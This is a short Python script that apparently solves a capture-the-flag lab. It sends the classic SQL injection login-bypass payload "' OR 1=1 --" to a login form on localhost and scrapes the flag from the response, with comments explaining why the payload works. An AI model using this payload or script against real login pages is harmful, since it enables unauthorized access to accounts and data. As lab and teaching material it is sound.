import requests
from bs4 import BeautifulSoup

TARGET_URL = "http://127.0.0.1:5002/login"

def run_sqli_exploit():
    """
    Performs a classic SQL injection attack to bypass login.
    """
    print(f"[+] Targeting URL: {TARGET_URL}")

    # The classic SQL injection payload.
    # The ' OR 1=1 closes the single quote around the username,
    # the OR 1=1 makes the WHERE clause always true,
    # and the -- comments out the rest of the query.
    payload = {
        'username': "' OR 1=1 --",
        'password': 'any'
    }

    print(f"[+] Sending malicious payload: username = \"{payload['username']}\"")

    try:
        response = requests.post(TARGET_URL, data=payload)
        response.raise_for_status()

        # Use BeautifulSoup to parse the HTML and find the flag
        soup = BeautifulSoup(response.text, 'html.parser')
        messages = soup.find_all('li')
        flag_found = False
        for message in messages:
            if "flag{" in message.text:
                print(f"\\n[+] SUCCESS! Found the flag: {message.text.split('flag{')[1].split('}')[0]}")
                flag = f"flag{{{message.text.split('flag{')[1].split('}')[0]}}}"
                print(f"    Full Flag: {flag}")
                flag_found = True
                break

        if not flag_found:
            print("[-] FAILURE: Could not find the flag in the response.")
            print("    Server response messages:")
            for message in messages:
                print(f"    - {message.text}")


    except requests.exceptions.RequestException as e:
        print(f"[-] ERROR: Failed to connect to the target. Is the CTF app running?")
        print(f"   Details: {e}")

if __name__ == '__main__':
    run_sqli_exploit()
